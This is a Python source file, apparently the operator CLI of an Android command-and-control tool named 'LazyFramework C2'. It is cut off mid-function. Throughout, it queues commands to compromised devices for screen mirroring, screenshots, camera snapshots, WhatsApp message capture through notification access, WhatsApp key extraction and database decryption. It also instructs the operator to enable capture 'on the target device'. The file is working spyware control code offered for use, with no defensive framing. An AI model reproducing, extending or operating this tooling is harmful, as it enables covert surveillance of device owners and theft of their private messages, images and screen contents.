#!/usr/bin/env python3
"""
LazyFramework C2 CLI - Complete with Screen Mirror
"""

import argparse
import sqlite3
import json
import os
import sys
import glob
import base64
import time
import shutil
from datetime import datetime
from database import (
    get_agents, get_commands, get_results, 
    save_command, delete_old_results, get_stats,
    get_agent, get_connection
)
import threading

# ==================== COLORS ====================
class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'
    UNDERLINE = '\033[4m'

def print_header(text):
    print(f"\n{Colors.BOLD}{Colors.BLUE}{'='*70}")
    print(f"  {text}")
    print(f"{'='*70}{Colors.ENDC}\n")

def print_success(text):
    print(f"{Colors.GREEN}✅ {text}{Colors.ENDC}")

def print_error(text):
    print(f"{Colors.RED}❌ {text}{Colors.ENDC}")

def print_warning(text):
    print(f"{Colors.YELLOW}⚠️  {text}{Colors.ENDC}")

def print_info(text):
    print(f"{Colors.CYAN}ℹ️  {text}{Colors.ENDC}")

def print_bold(text):
    print(f"{Colors.BOLD}{text}{Colors.ENDC}")

def print_dim(text):
    print(f"{Colors.DIM}{text}{Colors.ENDC}")

def format_file_size(size):
    if size <= 0:
        return "0 B"
    units = ["B", "KB", "MB", "GB", "TB"]
    digit_groups = int((len(str(size)) - 1) / 3)
    return f"{size / (1024 ** digit_groups):.1f} {units[digit_groups]}"

def format_timestamp(ts):
    try:
        if isinstance(ts, str):
            dt = datetime.fromisoformat(ts)
        else:
            dt = ts
        return dt.strftime('%Y-%m-%d %H:%M:%S')
    except:
        return str(ts)

# ==================== DATABASE RETRY WRAPPER ====================
def db_retry(func, *args, **kwargs):
    max_retries = 5
    last_error = None
    
    for attempt in range(max_retries):
        try:
            return func(*args, **kwargs)
        except sqlite3.OperationalError as e:
            if 'database is locked' in str(e) and attempt < max_retries - 1:
                wait_time = 0.5 * (attempt + 1)
                print_warning(f"Database locked, retrying in {wait_time}s... (attempt {attempt+1}/{max_retries})")
                time.sleep(wait_time)
                last_error = e
                continue
            raise e
        except Exception as e:
            raise e
    
    if last_error:
        raise last_error
    return None

# ==================== AGENTS COMMANDS ====================

def cmd_agents_list(args):
    agents = db_retry(get_agents, limit=1000)
    
    if not agents:
        print_warning("No agents connected")
        return
    
    print_header("📡 Connected Agents")
    print(f"{Colors.CYAN}{'Agent ID':<22} {'Device':<22} {'Android':<12} {'Last Seen':<22} {'Mirror':<8}{Colors.ENDC}")
    print("-" * 90)
    
    for agent in agents:
        agent_id = agent['agent_id'][:18] + "..." if len(agent['agent_id']) > 18 else agent['agent_id']
        device = (agent['device'] or 'Unknown')[:22]
        android = (agent['android_version'] or 'Unknown')[:12]
        last_seen = format_timestamp(agent['last_seen'])
        
        # Check mirror status
        mirror_status = "❌"
        screenshot_dir = 'screenshots'
        if os.path.exists(screenshot_dir):
            pattern = f"{screenshot_dir}/{agent['agent_id']}_latest.jpg"
            if os.path.exists(pattern):
                mirror_status = "✅"
        
        print(f"{agent_id:<22} {device:<22} {android:<12} {last_seen:<22} {mirror_status:<8}")
    
    print(f"\n{Colors.GREEN}Total: {len(agents)} agents{Colors.ENDC}\n")

def cmd_agents_show(args):
    agent = db_retry(get_agent, args.agent_id)
    
    if not agent:
        print_error(f"Agent {args.agent_id} not found")
        return
    
    print_header(f"📱 Agent: {args.agent_id}")
    print(f"Device:        {agent.get('device') or 'Unknown'}")
    print(f"Android:       {agent.get('android_version') or 'Unknown'}")
    print(f"Manufacturer:  {agent.get('manufacturer') or 'Unknown'}")
    print(f"Created:       {format_timestamp(agent.get('created_at'))}")
    print(f"Last Seen:     {format_timestamp(agent.get('last_seen'))}\n")
    
    # Check mirror status
    screenshot_dir = 'screenshots'
    mirror_active = False
    screenshot_count = 0
    if os.path.exists(screenshot_dir):
        pattern = f"{screenshot_dir}/{args.agent_id}_frame_*.jpg"
        screenshot_count = len(glob.glob(pattern))
        pattern2 = f"{screenshot_dir}/{args.agent_id}_latest.jpg"
        mirror_active = os.path.exists(pattern2)
    
    print_bold("📸 Mirror Status:")
    print(f"  Active:        {Colors.GREEN if mirror_active else Colors.RED}{mirror_active}{Colors.ENDC}")
    print(f"  Screenshots:   {screenshot_count}")
    print(f"  Latest:        {'Yes' if mirror_active else 'No'}\n")
    
    print_bold("📊 Recent Commands:")
    commands = db_retry(get_commands, agent_id=args.agent_id, limit=5)
    if commands:
        for cmd in commands:
            status_color = Colors.GREEN if cmd['status'] == 'sent' else Colors.YELLOW
            print(f"  [{cmd['id']}] {cmd['command'][:25]:<25} {status_color}{cmd['status']}{Colors.ENDC} {format_timestamp(cmd['created_at'])}")
    else:
        print_dim("  No commands yet")
    print()

# ==================== COMMAND COMMANDS ====================

def cmd_command_send(args):
    print_header("⚡ Send Command")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    if not args.command:
        print_error("Specify command with --command")
        return
    
    agent = db_retry(get_agent, args.agent_id)
    if not agent:
        print_warning(f"Agent {args.agent_id} not found in database, but command will be queued")
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command=args.command, status='pending')
    print_success(f"Command sent! Command ID: {cmd_id}")
    print(f"Agent:   {args.agent_id}")
    print(f"Command: {args.command}")
    
    if args.command.startswith('SCREEN'):
        print()
        print_info("📸 Screen Mirror Commands:")
        if args.command == 'SCREEN_START':
            print("  Agent will request screen recording permission")
            print("  User must accept on target device")
            print(f"  View screenshots: {Colors.CYAN}screenshot list -a {args.agent_id}{Colors.ENDC}")
        elif args.command == 'SCREEN_STOP':
            print("  Screen mirror will stop")
        elif args.command == 'SCREEN_PAUSE':
            print("  Screen mirror paused (no new screenshots)")
        elif args.command == 'SCREEN_RESUME':
            print("  Screen mirror resumed")
    
    print()

def cmd_command_list(args):
    print_header("⏳ Pending Commands")
    
    commands = db_retry(get_commands, status='pending', limit=50)
    
    if not commands:
        print_success("No pending commands")
        return
    
    print(f"{Colors.CYAN}{'ID':<6} {'Agent':<22} {'Command':<30} {'Created':<22}{Colors.ENDC}")
    print("-" * 80)
    
    for cmd in commands:
        agent_id = cmd['agent_id'][:18] + "..." if len(cmd['agent_id']) > 18 else cmd['agent_id']
        command = cmd['command'][:30]
        created = format_timestamp(cmd['created_at'])
        
        print(f"{cmd['id']:<6} {agent_id:<22} {command:<30} {created:<22}")
    
    print(f"\n{Colors.YELLOW}Total: {len(commands)} pending{Colors.ENDC}\n")

def cmd_command_history(args):
    print_header(f"📜 Command History for {args.agent_id}")
    
    commands = db_retry(get_commands, agent_id=args.agent_id, limit=20)
    
    if not commands:
        print_warning("No commands found")
        return
    
    print(f"{Colors.CYAN}{'ID':<6} {'Command':<30} {'Status':<12} {'Created':<22}{Colors.ENDC}")
    print("-" * 70)
    
    for cmd in commands:
        status_color = Colors.GREEN if cmd['status'] == 'sent' else Colors.YELLOW
        created = format_timestamp(cmd['created_at'])
        print(f"{cmd['id']:<6} {cmd['command'][:30]:<30} {status_color}{cmd['status']:<12}{Colors.ENDC} {created:<22}")
    
    print()

# ==================== MIRROR COMMANDS ====================

def cmd_mirror_start(args):
    """Start screen mirroring"""
    print_header("🪞 Screen Mirror - Start")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='SCREEN_START', status='pending')
    print_success(f"Mirror start command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print()
    print_info("📌 How it works:")
    print(f"   1. Agent will request screen recording permission")
    print(f"   2. User must accept the permission on target device")
    print(f"   3. Screenshots will be saved to: {Colors.CYAN}screenshots/{Colors.ENDC}")
    print(f"   4. View screenshots: {Colors.CYAN}python c2-cli.py screenshot list -a {args.agent_id}{Colors.ENDC}")
    print(f"   5. Live view: {Colors.CYAN}python c2-cli.py mirror live -a {args.agent_id}{Colors.ENDC}")
    print()

def cmd_mirror_stop(args):
    """Stop screen mirroring"""
    print_header("⏹️ Screen Mirror - Stop")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='SCREEN_STOP', status='pending')
    print_success(f"Mirror stop command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_mirror_pause(args):
    """Pause screen mirroring"""
    print_header("⏸️ Screen Mirror - Pause")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='SCREEN_PAUSE', status='pending')
    print_success(f"Mirror paused! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_mirror_resume(args):
    """Resume screen mirroring"""
    print_header("▶️ Screen Mirror - Resume")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='SCREEN_RESUME', status='pending')
    print_success(f"Mirror resumed! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_mirror_status(args):
    """Check mirror status"""
    print_header(f"🪞 Mirror Status for {args.agent_id}")
    
    # Check if agent exists
    agent = db_retry(get_agent, args.agent_id)
    if not agent:
        print_error(f"Agent {args.agent_id} not found")
        return
    
    # Check screenshots
    screenshot_dir = 'screenshots'
    mirror_active = False
    screenshot_count = 0
    latest_file = None
    
    if os.path.exists(screenshot_dir):
        pattern = f"{screenshot_dir}/{args.agent_id}_frame_*.jpg"
        files = glob.glob(pattern)
        screenshot_count = len(files)
        
        pattern2 = f"{screenshot_dir}/{args.agent_id}_latest.jpg"
        if os.path.exists(pattern2):
            mirror_active = True
            latest_file = pattern2
    
    print(f"Agent:        {args.agent_id}")
    print(f"Device:       {agent.get('device') or 'Unknown'}")
    print(f"Mirror Active: {Colors.GREEN if mirror_active else Colors.RED}{mirror_active}{Colors.ENDC}")
    print(f"Screenshots:  {screenshot_count}")
    
    if latest_file:
        size = os.path.getsize(latest_file)
        modified = datetime.fromtimestamp(os.path.getmtime(latest_file)).strftime('%Y-%m-%d %H:%M:%S')
        print(f"Latest:       {modified} ({format_file_size(size)})")
    
    # Get recent mirror commands
    commands = db_retry(get_commands, agent_id=args.agent_id, limit=10)
    mirror_commands = []
    for cmd in commands:
        if cmd['command'] in ['SCREEN_START', 'SCREEN_STOP', 'SCREEN_PAUSE', 'SCREEN_RESUME']:
            mirror_commands.append(cmd)
    
    if mirror_commands:
        print(f"\n{Colors.BOLD}Recent Mirror Commands:{Colors.ENDC}")
        for cmd in mirror_commands[:5]:
            status_color = Colors.GREEN if cmd['status'] == 'sent' else Colors.YELLOW
            print(f"  {cmd['command']:<15} {status_color}{cmd['status']}{Colors.ENDC} {format_timestamp(cmd['created_at'])}")
    
    print()

def cmd_mirror_live(args):
    """Live view of screen mirror"""
    print_header(f"🪞 Live View - {args.agent_id}")
    
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        print_error("No screenshots directory")
        return
    
    # Check if mirror is active
    latest_path = f"{screenshot_dir}/{args.agent_id}_latest.jpg"
    if not os.path.exists(latest_path):
        print_warning(f"No live screenshot for agent {args.agent_id}")
        print_info("Start mirror first: python c2-cli.py mirror start -a " + args.agent_id)
        return
    
    try:
        import subprocess
        import platform
        
        print_info("Opening latest screenshot...")
        print_dim(f"File: {latest_path}")
        
        # Open with default image viewer
        if platform.system() == 'Darwin':  # macOS
            subprocess.run(['open', latest_path])
        elif platform.system() == 'Windows':
            subprocess.run(['start', latest_path], shell=True)
        else:  # Linux
            subprocess.run(['xdg-open', latest_path])
        
        print_success("Screenshot opened in viewer")
        print_dim("Refresh to see latest: python c2-cli.py mirror live -a " + args.agent_id)
        
    except Exception as e:
        print_error(f"Error opening viewer: {e}")
        print_info(f"File location: {latest_path}")

def cmd_mirror_watch(args):
    """Watch screen mirror in real-time (auto-refresh)"""
    print_header(f"🪞 Watching - {args.agent_id}")
    
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        print_error("No screenshots directory")
        return
    
    latest_path = f"{screenshot_dir}/{args.agent_id}_latest.jpg"
    
    print_info(f"Watching for new screenshots... (Press Ctrl+C to stop)")
    print_dim(f"Directory: {screenshot_dir}")
    print()
    
    last_mtime = 0
    if os.path.exists(latest_path):
        last_mtime = os.path.getmtime(latest_path)
    
    try:
        while True:
            if os.path.exists(latest_path):
                current_mtime = os.path.getmtime(latest_path)
                if current_mtime > last_mtime:
                    last_mtime = current_mtime
                    size = os.path.getsize(latest_path)
                    timestamp = datetime.now().strftime('%H:%M:%S')
                    print(f"[{timestamp}] 📸 New screenshot: {format_file_size(size)}")
                    
                    # Try to open in viewer
                    try:
                        import subprocess
                        import platform
                        if platform.system() == 'Darwin':
                            subprocess.run(['open', latest_path])
                        elif platform.system() == 'Windows':
                            subprocess.run(['start', latest_path], shell=True)
                        else:
                            subprocess.run(['xdg-open', latest_path])
                    except:
                        pass
            time.sleep(2)
    except KeyboardInterrupt:
        print()
        print_success("Stopped watching")

# ==================== SCREENSHOT COMMANDS ====================

def cmd_screenshot_take(args):
    """Take screenshot from agent"""
    print_header("🖼️ Screenshot")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    agent = db_retry(get_agent, args.agent_id)
    if not agent:
        print_warning(f"Agent {args.agent_id} not found, but command will be queued")
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='SCREENSHOT', status='pending')
    print_success(f"Screenshot command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print_dim("Check screenshots folder for output\n")

def cmd_screenshot_list(args):
    """List screenshots from agent"""
    print_header(f"🖼️ Screenshots for {args.agent_id}")
    
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        print_warning("No screenshots directory")
        return
    
    pattern = f"{screenshot_dir}/{args.agent_id}_screenshot_*.jpg"
    files = glob.glob(pattern)
    
    # Also include frame files
    pattern2 = f"{screenshot_dir}/{args.agent_id}_frame_*.jpg"
    files.extend(glob.glob(pattern2))
    
    if not files:
        print_warning(f"No screenshots for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    total_size = 0
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        total_size += size
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        
        is_latest = "⭐ " if "latest" in filename else "   "
        print(f"{is_latest}{filename:<43} {size_str:<12} {modified:<22}")
    
    print(f"\n{Colors.GREEN}Total: {len(files)} screenshots ({format_file_size(total_size)}){Colors.ENDC}\n")

def cmd_screenshot_get(args):
    """Get specific screenshot"""
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        print_error("No screenshots directory")
        return
    
    pattern = f"{screenshot_dir}/{args.agent_id}_screenshot_*.jpg"
    files = glob.glob(pattern)
    
    # Also include frame files
    pattern2 = f"{screenshot_dir}/{args.agent_id}_frame_*.jpg"
    files.extend(glob.glob(pattern2))
    
    if not files:
        print_error(f"No screenshots for agent {args.agent_id}")
        return
    
    if args.index is not None:
        if args.index < 0 or args.index >= len(files):
            print_error(f"Index out of range (0-{len(files)-1})")
            return
        files = [sorted(files, reverse=True)[args.index]]
    
    for f in files:
        filename = os.path.basename(f)
        output = args.output or filename
        shutil.copy2(f, output)
        print_success(f"Screenshot saved: {output}")
        print(f"Size: {format_file_size(os.path.getsize(output))}")

# ==================== CAMERA COMMANDS ====================

def cmd_camera_snapshot(args):
    """Take camera snapshot from agent"""
    print_header("📷 Camera Snapshot")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='CAMERA_SNAPSHOT', status='pending')
    print_success(f"Camera snapshot command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print_dim("Check photos folder for output\n")

def cmd_camera_list(args):
    """List photos from agent"""
    print_header(f"📷 Photos for {args.agent_id}")
    
    photo_dir = 'photos'
    if not os.path.exists(photo_dir):
        print_warning("No photos directory")
        return
    
    pattern = f"{photo_dir}/{args.agent_id}_snapshot_*.jpg"
    files = glob.glob(pattern)
    
    if not files:
        print_warning(f"No photos for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    total_size = 0
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        total_size += size
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        
        print(f"{filename:<45} {size_str:<12} {modified:<22}")
    
    print(f"\n{Colors.GREEN}Total: {len(files)} photos ({format_file_size(total_size)}){Colors.ENDC}\n")

# ==================== WALLPAPER COMMANDS ====================

def cmd_wallpaper_set(args):
    """Set wallpaper from URL or file"""
    print_header("🖼️ Set Wallpaper")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    if not args.image:
        print_error("Specify image URL or path with --image")
        return
    
    if os.path.exists(args.image):
        try:
            with open(args.image, 'rb') as f:
                image_data = base64.b64encode(f.read()).decode()
            command = f"SET_WALLPAPER {image_data}"
            print_info(f"📁 Using local file: {args.image} ({format_file_size(os.path.getsize(args.image))})")
        except Exception as e:
            print_error(f"Error reading file: {e}")
            return
    else:
        command = f"SET_WALLPAPER {args.image}"
        print_info(f"🌐 Using URL: {args.image}")
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command=command, status='pending')
    print_success(f"Wallpaper command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

# ==================== RESULTS COMMANDS ====================

def cmd_results_list(args):
    """List results from agent"""
    print_header(f"📊 Results for {args.agent_id}")
    
    limit = args.limit or 20
    results = db_retry(get_results, agent_id=args.agent_id, limit=limit)
    
    if not results:
        print_warning("No results for this agent")
        return
    
    print(f"{Colors.CYAN}{'ID':<6} {'Command':<25} {'Size':<12} {'Created':<22}{Colors.ENDC}")
    print("-" * 65)
    
    for result in results:
        command = result['command'][:25]
        size = f"{result['result_size']/1024:.1f}KB" if result['result_size'] else "0KB"
        created = format_timestamp(result['created_at'])
        print(f"{result['id']:<6} {command:<25} {size:<12} {created:<22}")
    
    print(f"\n{Colors.GREEN}Total: {len(results)} results{Colors.ENDC}")
    print_dim(f"Use 'results show <ID>' to view details\n")

def cmd_results_show(args):
    """Show specific result"""
    try:
        conn = get_connection()
        cursor = conn.cursor()
        cursor.execute('SELECT * FROM results WHERE id = ?', (args.result_id,))
        row = cursor.fetchone()
        conn.close()
    except sqlite3.OperationalError as e:
        if 'database is locked' in str(e):
            print_warning("Database locked, retrying...")
            time.sleep(1)
            conn = get_connection()
            cursor = conn.cursor()
            cursor.execute('SELECT * FROM results WHERE id = ?', (args.result_id,))
            row = cursor.fetchone()
            conn.close()
        else:
            raise e
    
    if not row:
        print_error(f"Result {args.result_id} not found")
        return
    
    print_header(f"📄 Result: {args.result_id}")
    print(f"Agent:   {row['agent_id']}")
    print(f"Command: {row['command']}")
    print(f"Size:    {row['result_size']} bytes ({format_file_size(row['result_size'] or 0)})")
    print(f"Created: {format_timestamp(row['created_at'])}\n")
    
    print_bold("📝 Content:")
    print("-" * 60)
    
    try:
        data = json.loads(row['result'])
        print(json.dumps(data, indent=2))
    except:
        content = row['result']
        if len(content) > 5000:
            print(content[:5000] + f"\n\n... (truncated, {len(content)} total characters)")
            print_dim(f"Use 'results export {args.result_id}' to export full result")
        else:
            print(content)
    
    print()

def cmd_results_export(args):
    """Export result to file"""
    try:
        conn = get_connection()
        cursor = conn.cursor()
        cursor.execute('SELECT * FROM results WHERE id = ?', (args.result_id,))
        row = cursor.fetchone()
        conn.close()
    except sqlite3.OperationalError as e:
        if 'database is locked' in str(e):
            print_warning("Database locked, retrying...")
            time.sleep(1)
            conn = get_connection()
            cursor = conn.cursor()
            cursor.execute('SELECT * FROM results WHERE id = ?', (args.result_id,))
            row = cursor.fetchone()
            conn.close()
        else:
            raise e
    
    if not row:
        print_error(f"Result {args.result_id} not found")
        return
    
    filename = args.output or f"result_{args.result_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    
    try:
        data = json.loads(row['result'])
        with open(filename, 'w') as f:
            json.dump(data, f, indent=2)
    except:
        with open(filename, 'w') as f:
            f.write(row['result'])
    
    print_success(f"Result exported to: {filename}")
    print(f"Size: {format_file_size(os.path.getsize(filename))}\n")

# ==================== WHATSAPP COMMANDS ====================

def cmd_wa_start(args):
    """Start WhatsApp message capture"""
    print_header("💬 WhatsApp Capture - Start")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_START', status='pending')
    print_success(f"WhatsApp capture started! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print()
    print_warning("⚠️  IMPORTANT:")
    print("1. On the target device, go to: Settings → Notification Access")
    print("2. Find and enable 'LazyAgent' or 'Notification Listener'")
    print("3. All WhatsApp messages will now be captured\n")

def cmd_wa_stop(args):
    """Stop WhatsApp message capture"""
    print_header("💬 WhatsApp Capture - Stop")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_STOP', status='pending')
    print_success(f"WhatsApp capture stopped! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_wa_dump(args):
    """Dump captured WhatsApp messages"""
    print_header("💬 WhatsApp Messages - Dump")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_DUMP', status='pending')
    print_success(f"Dump command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print_info("Buffer will be cleared after dump\n")

def cmd_wa_stats(args):
    """Get WhatsApp capture statistics"""
    print_header("💬 WhatsApp Capture - Statistics")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_STATS', status='pending')
    print_success(f"Stats command sent! Command ID: {cmd_id}")
    print_dim("Check results for statistics\n")

def cmd_wa_clear(args):
    """Clear captured WhatsApp messages buffer"""
    print_header("💬 WhatsApp Capture - Clear Buffer")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_CLEAR', status='pending')
    print_success(f"Clear command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_wa_clear_files(args):
    """Clear all WhatsApp message files from server"""
    print_header("🗑️ Clear WhatsApp Files")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_CLEAR', status='pending')
    print_success(f"Clear command sent! Command ID: {cmd_id}")
    
    msg_dir = 'whatsapp_messages'
    deleted_count = 0
    deleted_size = 0
    
    if os.path.exists(msg_dir):
        pattern = f"{msg_dir}/{args.agent_id}_messages_*.txt"
        files = glob.glob(pattern)
        
        for f in files:
            try:
                deleted_size += os.path.getsize(f)
                os.remove(f)
                deleted_count += 1
            except:
                pass
    
    if deleted_count > 0:
        print_success(f"Deleted {deleted_count} local files ({format_file_size(deleted_size)})")
    else:
        print_info("No local files to delete")
    
    print()

def cmd_wa_rotate(args):
    """Rotate WhatsApp messages (dump and clear)"""
    print_header("🔄 Rotate WhatsApp Messages")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    print_info("Dumping messages...")
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_DUMP', status='pending')
    print_success(f"Dump command sent! Command ID: {cmd_id}")
    
    print_info("Clearing buffer...")
    cmd_id2 = db_retry(save_command, agent_id=args.agent_id, command='WA_CAPTURE_CLEAR', status='pending')
    print_success(f"Clear command sent! Command ID: {cmd_id2}")
    
    print()
    print_success("Messages rotated! (dumped and cleared)\n")

def cmd_wa_clean(args):
    """Clean old WhatsApp message files"""
    print_header("🧹 Clean WhatsApp Files")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    days = args.days or 7
    
    msg_dir = 'whatsapp_messages'
    if not os.path.exists(msg_dir):
        print_warning("No WhatsApp messages directory")
        return
    
    pattern = f"{msg_dir}/{args.agent_id}_messages_*.txt"
    files = glob.glob(pattern)
    
    deleted_count = 0
    deleted_size = 0
    now = datetime.now()
    
    for f in files:
        mtime = datetime.fromtimestamp(os.path.getmtime(f))
        if (now - mtime).days > days:
            try:
                deleted_size += os.path.getsize(f)
                os.remove(f)
                deleted_count += 1
            except:
                pass
    
    if deleted_count > 0:
        print_success(f"Deleted {deleted_count} files older than {days} days ({format_file_size(deleted_size)})")
    else:
        print_info(f"No files older than {days} days")
    print()

def cmd_wa_list(args):
    """List captured WhatsApp message files"""
    print_header(f"💬 WhatsApp Messages for {args.agent_id}")
    
    msg_dir = 'whatsapp_messages'
    if not os.path.exists(msg_dir):
        print_warning("No WhatsApp messages directory")
        return
    
    pattern = f"{msg_dir}/{args.agent_id}_messages_*.txt"
    files = glob.glob(pattern)
    
    if not files:
        print_warning(f"No WhatsApp messages for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    total_size = 0
    total_lines = 0
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        total_size += size
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        
        try:
            with open(f, 'r', encoding='utf-8') as file:
                line_count = len(file.readlines())
                total_lines += line_count
        except:
            line_count = 0
        
        print(f"{filename:<45} {size_str:<12} {modified:<22}")
    
    print(f"\n{Colors.GREEN}Total: {len(files)} files, {format_file_size(total_size)}, {total_lines} messages{Colors.ENDC}\n")

def cmd_wa_show(args):
    """Show captured WhatsApp messages content"""
    msg_dir = 'whatsapp_messages'
    if not os.path.exists(msg_dir):
        print_error("No WhatsApp messages directory")
        return
    
    pattern = f"{msg_dir}/{args.agent_id}_messages_*.txt"
    files = glob.glob(pattern)
    
    if not files:
        print_error(f"No WhatsApp messages for agent {args.agent_id}")
        return
    
    latest = max(files, key=os.path.getmtime)
    
    print_header(f"💬 WhatsApp Messages (Latest)")
    print_dim(f"File: {os.path.basename(latest)}")
    print_dim(f"Size: {format_file_size(os.path.getsize(latest))}")
    print_dim(f"Modified: {datetime.fromtimestamp(os.path.getmtime(latest)).strftime('%Y-%m-%d %H:%M:%S')}")
    print("-" * 70)
    
    try:
        with open(latest, 'r', encoding='utf-8') as f:
            content = f.read()
            if len(content) > 10000:
                print(content[:10000])
                print(f"\n... (truncated, {len(content)} total characters)")
                print_dim("Use 'wa show -a <AGENT_ID> --output file.txt' to save full content")
            else:
                print(content)
    except Exception as e:
        print_error(f"Error reading file: {e}")

# ==================== WHATSAPP DECRYPT COMMANDS ====================

def cmd_wa_backup_info(args):
    """Get WhatsApp backup information"""
    print_header("🔓 WhatsApp Backup Info")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_BACKUP_INFO', status='pending')
    print_success(f"Backup info command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}\n")

def cmd_wa_extract_key(args):
    """Extract WhatsApp encryption key"""
    print_header("🔑 Extract WhatsApp Key")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_EXTRACT_KEY', status='pending')
    print_success(f"Extract key command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print()
    print_warning("📌 Note:")
    print("  - If device is rooted, key will be extracted automatically")
    print("  - If not rooted, follow the backup instructions from WA_BACKUP_INFO\n")

def cmd_wa_decrypt_db(args):
    """Decrypt WhatsApp database"""
    print_header("🔓 Decrypt WhatsApp Database")
    
    if not args.agent_id:
        print_error("Specify agent with --agent-id")
        return
    
    cmd_id = db_retry(save_command, agent_id=args.agent_id, command='WA_DECRYPT_DB', status='pending')
    print_success(f"Decrypt command sent! Command ID: {cmd_id}")
    print(f"Agent: {args.agent_id}")
    print()
    print_warning("📌 Requirements:")
    print("  1. WhatsApp key must be extracted first (WA_EXTRACT_KEY)")
    print("  2. WhatsApp database file must exist")
    print("  3. Device must have sufficient storage\n")

def cmd_wa_decrypted_list(args):
    """List decrypted WhatsApp databases"""
    print_header(f"🔓 Decrypted Databases for {args.agent_id}")
    
    decrypted_dir = 'whatsapp_decrypted'
    if not os.path.exists(decrypted_dir):
        print_warning("No decrypted databases directory")
        return
    
    pattern = f"{decrypted_dir}/{args.agent_id}_decrypted_*.db"
    files = glob.glob(pattern)
    
    if not files:
        print_warning(f"No decrypted databases for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    total_size = 0
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        total_size += size
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        
        messages_file = f.replace('.db', '_messages.txt')
        has_messages = os.path.exists(messages_file)
        
